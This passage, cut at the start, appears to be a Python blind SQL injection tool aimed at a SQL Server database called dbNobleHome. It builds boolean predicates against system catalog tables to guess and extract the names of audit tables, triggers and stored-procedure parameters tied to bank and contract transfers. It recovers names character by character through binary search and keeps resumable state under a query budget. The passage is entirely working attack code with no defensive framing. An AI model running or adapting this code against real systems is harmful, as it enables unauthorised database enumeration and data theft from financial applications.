        r = probe_bool(p_like(D_OID(), pat), 'O2PAT_%d' % idx, soft=True)
        m[key] = {'pat': pat, 'r': None if r is None else bool(r)}
        save_state()
        print('O2PAT %s %s=%s' % (pat, key, m[key]['r']))
    m['done'] = True
    save_state()


def phase_obj2_chars2():
    m = state['obj2']
    oid = D_OID()
    if not oid or 'name' in m or not m.get('name_len') or m.get('chars_done'):
        return
    L = int(m['name_len'])
    pref = m.get('name_prefix') or ''
    pos = len(pref) + 1
    while pos <= L:
        lo, hi = 47, 123
        while hi - lo > 1:
            mid = (lo + hi) // 2
            r = probe_bool(p_asc(oid, pos, mid), 'O2C%d_%d' % (pos, mid), soft=True)
            if r is None:
                return
            if r:
                hi = mid
            else:
                lo = mid
        ch = chr(hi)
        pref += ch
        m['name_prefix'] = pref
        save_state()
        print('O2C2 prefix=%s' % pref)
        pos += 1
    m['name'] = pref
    m['chars_done'] = True
    save_state()
    r = probe_bool(p_cand(oid, pref), 'O2VERIFY', soft=True)
    m['verify'] = None if r is None else bool(r)
    save_state()
    print('O2VERIFY=%s name=%s' % (m['verify'], pref))



# ======================= intent 20035 new phases =======================

AUDIT_CANDS = ['contract_transfer_audit', 'contract_transfer_audit_log',
               'contract_transfer_audit_logs', 'contract_transfer_history',
               'contract_transfer_log', 'contract_transfer_logs',
               'contract_transfer_audit_trail', 'ContractTransferAudit',
               'ContractTransferAuditLog', 'ContractTransferLog',
               'ContractTransferHistory', 'audit_contract_transfer',
               'contract_transfer_change_log', 'contract_transfer_audit_insert',
               'contract_transfer_audit_update', 'contract_transfer_audit_insert_update',
               'contract_transfer_audits', 'contract_transfer_audit_record',
               'contract_transfer_audit_data', 'contract_transfer_audit_detail',
               'contracttransfer_audit', 'contracttransfer_audit_log',
               'contract_transfer_audit_history', 'contract_transfer_audit_table']

INTENT_SP1 = ['@fromBank', '@toBank', '@transferAt', '@transferDate', '@createdBy',
              '@updatedBy', '@isActive', '@status', '@amount', '@fee', '@note',
              '@content', '@type', '@method', '@otp', '@confirmCode',
              '@transferContent', '@signature', '@hash']

TRG_CANDS = ['tr_contract_transfer_audit_log_insert',
             'tr_contract_transfer_audit_log_update',
             'tr_contract_transfer_audit_log_delete',
             'trg_contract_transfer_audit_log_insert',
             'tr_contract_transfer_log_after_insert',
             'tr_contract_transfer_log_after_update',
             'tr_contract_transfer_log_audit_insert',
             'tr_contract_transfer_change_on_insert']


def p_tbl_audit_ex():
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.tables WHERE name LIKE N'%audit%')>0"


def p_tbl_audit_lenle(mid):
    return ("(SELECT LEN(MIN(name)) FROM dbNobleHome.sys.tables"
            " WHERE name LIKE '%audit%')<=%d" % mid)


def p_tbl_audit_asc(pos, mid):
    return ("(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM dbNobleHome.sys.tables"
            " WHERE name LIKE '%%audit%%')<=%d" % (pos, mid))


def p_tbl_name_eq(nm):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.tables WHERE name=N'%s')>0"
            % nm.replace("'", "''"))


def p_dep_name_eq(nm):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_expression_dependencies"
            " WHERE referencing_id=%d AND referenced_entity_name=N'%s')>0"
            % (D_OID(), nm.replace("'", "''")))


def phase_audit_name():
    a = state.setdefault('audit', {})
    if a.get('done'):
        return
    CAP = 36
    if N >= CAP:
        return
    if 'recheck' not in a:
        r = probe_bool(p_dep_entkw('audit'), 'AUD_RECHK', soft=True)
        a['recheck'] = None if r is None else bool(r)
        save_state()
        print('AUD recheck=%s' % a['recheck'])
    if not a.get('recheck'):
        return
    cands = a.setdefault('cands', {})
    if not a.get('cand_done'):
        for i, nm in enumerate(AUDIT_CANDS):
            if nm in cands:
                continue
            if N >= CAP:
                return
            r = probe_bool(p_dep_name_eq(nm), 'AUDC_%d' % i, soft=True)
            cands[nm] = None if r is None else bool(r)
            save_state()
            print('AUDC %s=%s' % (nm, cands[nm]))
            if r:
                a['name'] = nm
                a['cand_done'] = True
                a['done'] = True
                save_state()
                print('AUD_NAME_HIT %s' % nm)
                return
        a['cand_done'] = True
        save_state()
    if N >= CAP:
        return
    if 'tbl_ex' not in a:
        r = probe_bool(p_tbl_audit_ex(), 'AUD_TEX', soft=True)
        a['tbl_ex'] = None if r is None else bool(r)
        save_state()
        print('AUD tbl_ex=%s' % a['tbl_ex'])
    if not a.get('tbl_ex'):
        a['done'] = True
        save_state()
        return
    tcan = a.setdefault('tcands', {})
    if not a.get('tcand_done'):
        for i, nm in enumerate(AUDIT_CANDS):
            if nm in tcan:
                continue
            if N >= CAP:
                return
            r = probe_bool(p_tbl_name_eq(nm), 'AUDTC_%d' % i, soft=True)
            tcan[nm] = None if r is None else bool(r)
            save_state()
            if r:
                a['name'] = nm
                a['tcand_done'] = True
                a['done'] = True
                save_state()
                print('AUD_TBL_HIT %s' % nm)
                return
        a['tcand_done'] = True
        save_state()
    if N >= CAP:
        return
    if 'tbl_len' not in a:
        lo, hi = 0, 64
        while hi - lo > 1:
            if N >= CAP:
                return
            mid = (lo + hi) // 2
            r = probe_bool(p_tbl_audit_lenle(mid), 'AUDL_%d' % mid, soft=True)
            if r is None:
                return
            if r:
                hi = mid
            else:
                lo = mid
        a['tbl_len'] = hi
        save_state()
        print('AUD tbl_len=%d' % hi)
    L = int(a.get('tbl_len') or 0)
    pref = a.get('tbl_pref') or ''
    pos = len(pref) + 1
    while pos <= L:
        if N >= CAP:
            return
        lo, hi = 47, 123
        while hi - lo > 1:
            if N >= CAP:
                return
            mid = (lo + hi) // 2
            r = probe_bool(p_tbl_audit_asc(pos, mid), 'AUDA_%d_%d' % (pos, mid), soft=True)
            if r is None:
                return
            if r:
                hi = mid
            else:
                lo = mid
        pref += chr(hi)
        a['tbl_pref'] = pref
        save_state()
        print('AUD pref=%s' % pref)
        pos += 1
    if L > 0 and len(pref) == L:
        a['name'] = pref
        r = probe_bool(p_tbl_name_eq(pref), 'AUD_TV', soft=True)
        a['tbl_verified'] = None if r is None else bool(r)
        if N < CAP:
            r2 = probe_bool(p_dep_name_eq(pref), 'AUD_DV', soft=True)
            a['dep_verified'] = None if r2 is None else bool(r2)
        a['done'] = True
        save_state()
        print('AUD_NAME_DONE %s' % pref)


def phase_sp1_more():
    m = state['sp1'].setdefault('more', {})
    if m.get('done'):
        return
    CAP = 58
    for pn in ('@userId', '@id', '@contractId'):
        if pn in m:
            continue
        if N >= CAP:
            return
        r = probe_bool(p_sp1pcand(pn), 'SP1V_' + pn.replace('@', ''), soft=True)
        m[pn] = None if r is None else bool(r)
        save_state()
        print('SP1V %s=%s' % (pn, m[pn]))
    for nn in (13, 14, 15):
        k = 'gt%d' % nn
        if k in m:
            continue
        if N >= CAP:
            return
        r = probe_bool(p_sp1pc(nn), 'SP1C_%d' % nn, soft=True)
        m[k] = None if r is None else bool(r)
        save_state()
        print('SP1C %s=%s' % (k, m[k]))
    cands = m.setdefault('cand', {})
    extp = state['sp1'].get('ext', {}).get('params', {})
    for i, pn in enumerate(INTENT_SP1):
        if pn in extp or pn in cands:
            continue
        if N >= CAP:
            return
        r = probe_bool(p_sp1pcand(pn), 'SP1NW_%d' % i, soft=True)
        cands[pn] = None if r is None else bool(r)
        save_state()
        print('SP1NW %s=%s' % (pn, cands[pn]))
    m['done'] = True
    save_state()


def phase_trg_cands():
    t = state['obj2'].setdefault('tcand', {})
    if t.get('done'):
        return
    CAP = 80
    for i, nm in enumerate(TRG_CANDS):
        if nm in t:
            continue
        if N >= CAP:
            return
        r = probe_bool(p_cand(D_OID(), nm), 'O2TC_%d' % i, soft=True)
        t[nm] = None if r is None else bool(r)
        save_state()
        print('O2TC %s=%s' % (nm, t[nm]))
        if r:
            t['hit'] = nm
            print('O2TC_HIT %s' % nm)
            break
    t['done'] = True
    save_state()



# ================= intent 20088 new phases =================

def p_sp1_defkw5(kw):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE "
            "object_id=OBJECT_ID('dbNobleHome..sp_contract_transfer_set') AND " +
            "definition LIKE N'%" + kw + "%')>0")

def p_sp1_ptok5(kw):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.parameters WHERE "
            "object_id=OBJECT_ID('dbNobleHome..sp_contract_transfer_set') AND " +
            "name LIKE N'%" + kw + "%')>0")

def p_o2_tok5(kw):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE "
            "object_id=676965538 AND name LIKE N'%" + kw + "%')>0")

def p_o2_len_eq5(mid):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE "
            "object_id=676965538 AND name=N'%s')>0" % mid)

def p_aud_lenle5(mid):
    return ("(SELECT LEN(MIN(referenced_entity_name)) FROM "
            "dbNobleHome.sys.sql_expression_dependencies WHERE "
            "referencing_id=676965538 AND referenced_entity_name LIKE N'%audit%')<=" + str(mid))

def p_aud_pat5(pat):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_expression_dependencies WHERE "
            "referencing_id=676965538 AND referenced_entity_name LIKE N'" + pat + "')>0")

def p_o2_ascle5(pos, mid):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE "
            "object_id=676965538 AND ASCII(SUBSTRING(name,%d,1))<=%d)>0" % (pos, mid))

def p_o2_like5(pat):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE "
            "object_id=676965538 AND name LIKE N'" + pat + "')>0")

def _chk_len(preds):
    for tg, pr in preds:
        if len(pr) > 180:
            print('PRED_TOO_LONG_BUILD %s len=%d' % (tg, len(pr)))

def phase_g5_gate():
    g = state.setdefault('g5', {})
    if g.get('gate') is not None: return
    r = probe_bool("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE object_id=676965538)>0", 'G5GATE')
    if r is None: return
    g['gate'] = bool(r); save_state(); print('G5GATE=%s' % g['gate'])

def phase_g5_sp1_defkw():
    g = state.setdefault('g5', {}).setdefault('sp1dk', {})
    if g.get('done'): return
    for kw in ['insert','update','transfer','contract','status','amount','bank','account']:
        if kw in g: continue
        pr = p_sp1_defkw5(kw)
        _chk_len([('SD_'+kw, pr)])
        r = probe_bool(pr, 'G5SD_' + kw, soft=True)
        if r is None:
            g[kw] = None; save_state(); continue
        g[kw] = bool(r); save_state(); print('G5SD %s=%s' % (kw, g[kw]))
    g['done'] = True; save_state()

def phase_g5_sp1_ptok():
    g = state.setdefault('g5', {}).setdefault('sp1pt', {})
    if g.get('done'): return
    for kw in ['bank','from','to','date','fee','content','note','code','sign','amount']:
        if kw in g: continue
        pr = p_sp1_ptok5(kw)
        _chk_len([('PT_'+kw, pr)])
        r = probe_bool(pr, 'G5PT_' + kw, soft=True)
        if r is None:
            g[kw] = None; save_state(); continue
        g[kw] = bool(r); save_state(); print('G5PT %s=%s' % (kw, g[kw]))
    g['done'] = True; save_state()

def phase_g5_obj2_tok():
    g = state.setdefault('g5', {}).setdefault('o2tok', {})
    if g.get('done'): return
    for kw in ['contract','transfer','audit','log','history','change','track','after','insert','update','delete','record']:
        if kw in g: continue
        pr = p_o2_tok5(kw)
        _chk_len([('OT_'+kw, pr)])
        r = probe_bool(pr, 'G5OT_' + kw, soft=True)
        if r is None:
            g[kw] = None; save_state(); continue
        g[kw] = bool(r); save_state(); print('G5OT %s=%s' % (kw, g[kw]))
    g['done'] = True; save_state()

def phase_g5_obj2_pat():
    g = state.setdefault('g5', {}).setdefault('o2pat', {})
    if g.get('done'): return
    pats = ['t[_]contract[_]transfer%', 'tr[_]contract[_]transfer%',
            'trg[_]contract[_]transfer%', 'trigger[_]contract[_]transfer%',
            't[_]%audit%', 'tr[_]%audit%', 'trg[_]%audit%',
            'tr[_]%update%', 'trg[_]%update%', 'trigger[_]%audit%',
            '%[_]insert[_]update%', '%[_]update[_]delete%', '%[_]after[_]update%',
            '%[_]after[_]insert%', '%[_]audit[_]insert%', '%[_]audit[_]update%']
    for pat in pats:
        if pat in g: continue
        pr = p_o2_like5(pat)
        _chk_len([('OP_'+pat, pr)])
        r = probe_bool(pr, 'G5OP_' + str(abs(hash(pat)) % 100000), soft=True)
        if r is None:
            g[pat] = None; save_state(); continue
        g[pat] = bool(r); save_state(); print('G5OP %s=%s' % (pat, g[pat]))
        if r:
            g.setdefault('hits', []).append(pat)
    g['done'] = True; save_state()

def phase_g5_audit_len():
    a = state.setdefault('g5', {}).setdefault('audlen', {})
    if a.get('done'): return
    if 'lo' not in a: a['lo'], a['hi'] = 1, 64
    lo, hi = a['lo'], a['hi']
    while lo < hi and N < BUDGET:
        mid = (lo + hi) // 2
        pr = p_aud_lenle5(mid)
        _chk_len([('AL_%d' % mid, pr)])
        r = probe_bool(pr, 'G5AL_%d' % mid, soft=True)
        if r is None: return
        if r: hi = mid
        else: lo = mid + 1
        a['lo'], a['hi'] = lo, hi; save_state()
        print('G5AL z=[%d,%d]' % (lo, hi))
    if lo == hi:
        a['len'] = lo; a['done'] = True; save_state(); print('G5AUDLEN=%d' % lo)

def phase_g5_audit_pat():
    g = state.setdefault('g5', {}).setdefault('audpat', {})
    if g.get('done'): return
    pats = ['%contract_transfer_audit%', '%contracttransfer_audit%',
            '%audit_log%', '%audit_logs%', '%audit_history%', '%audit_trail%',
            '%audit_change%', '%audit_record%', '%audit_contract%', '%audit_transfer%',
            'contract_transfer_audit%', 'audit_%', '%_audit']
    for pat in pats:
        if pat in g: continue
        pr = p_aud_pat5(pat)
        _chk_len([('AP_'+pat, pr)])
        r = probe_bool(pr, 'G5AP_' + str(abs(hash(pat)) % 100000), soft=True)
        if r is None:
            g[pat] = None; save_state(); continue
        g[pat] = bool(r); save_state(); print('G5AP %s=%s' % (pat, g[pat]))
        if r: g.setdefault('hits', []).append(pat)
    g['done'] = True; save_state()

def phase_g5_obj2_chars():
    o = state['obj2']
    if o.get('chars_done'): return
    pref = o.get('name_prefix') or ''
    ln = int(o.get('name_len') or 0)
    pos = len(pref) + 1
    while pos <= ln:
        # digit?
        r = probe_bool(p_o2_ascle5(pos, 57), 'G5OC_%d_d' % pos, soft=True)
        if r is None: return
        if r:
            lo, hi = 48, 57
            while lo < hi:
                mid = (lo + hi) // 2
                r2 = probe_bool(p_o2_ascle5(pos, mid), 'G5OC_%d_%d' % (pos, mid), soft=True)
                if r2 is None: return
                if r2: hi = mid
                else: lo = mid + 1
            ch = chr(lo)
        else:
            r2 = probe_bool(p_o2_ascle5(pos, 95), 'G5OC_%d_u' % pos, soft=True)
            if r2 is None: return
            if r2:
                ch = '_'
            else:
                lo, hi = 97, 122
                while lo < hi:
                    mid = (lo + hi) // 2
                    r3 = probe_bool(p_o2_ascle5(pos, mid), 'G5OC_%d_%d' % (pos, mid), soft=True)
                    if r3 is None: return
                    if r3: hi = mid
                    else: lo = mid + 1
                ch = chr(lo)
        pref += ch
        o['name_prefix'] = pref; o['name_pos'] = pos; save_state()
        print('G5NAME pos=%d ch=%s pref=%s' % (pos, ch, pref))
        pos += 1
    if pos > ln:
        o['chars_done'] = True; save_state(); print('G5NAME_DONE %s' % pref)


def main():
    try:
        phase_g5_gate()
        phase_g5_sp1_defkw()
        phase_g5_sp1_ptok()
        phase_g5_obj2_tok()
        phase_g5_obj2_pat()
        phase_g5_audit_len()
        phase_g5_audit_pat()
        phase_g5_obj2_chars()
    except StopRun as e:
        print('STOP %s n=%d t=%d' % (e.reason, N, int(time.time() - T0)))
    except Exception as e:
        print('EXC %s: %s' % (type(e).__name__, str(e)[:300]))
    print('SUMMARY ' + json.dumps({
        'run_seq': RUN_SEQ, 'n': N, 't': int(time.time() - T0),
        'g5': state.get('g5'), 'obj2_prefix': state['obj2'].get('name_prefix'),
        'obj2_chars_done': state['obj2'].get('chars_done'),
        'sp1_defkw': state.get('g5', {}).get('sp1dk'),
    }, ensure_ascii=False)[:4000])
    print('ALL_DONE=False')
    print('DONE')


main()
